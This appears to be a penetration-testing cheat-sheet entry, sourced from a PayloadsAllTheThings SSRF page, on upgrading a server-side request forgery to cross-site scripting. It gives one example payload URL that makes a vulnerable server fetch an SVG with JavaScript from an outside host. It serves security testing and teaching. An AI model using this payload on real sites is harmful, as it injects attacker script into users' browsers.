---
id: patt-server-side-request-forgery-upgrade-to-xss
name: Server Side Request Forgery — Upgrade to XSS
description: When the SSRF doesn't have any critical impact, the network is segmented and you can't reach other machine, the SSRF doesn't allow you to exfiltrate files from 
tags: [web, payloadsallthethings, ssrf]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Server Side Request Forgery/README.md
---

## Upgrade to XSS

When the SSRF doesn't have any critical impact, the network is segmented and you can't reach other machine, the SSRF doesn't allow you to exfiltrate files from the server.

You can try to upgrade the SSRF to an XSS, by including an SVG file containing Javascript code.

```bash
https://example.com/ssrf.php?url=http://brutelogic.com.br/poc.svg
```
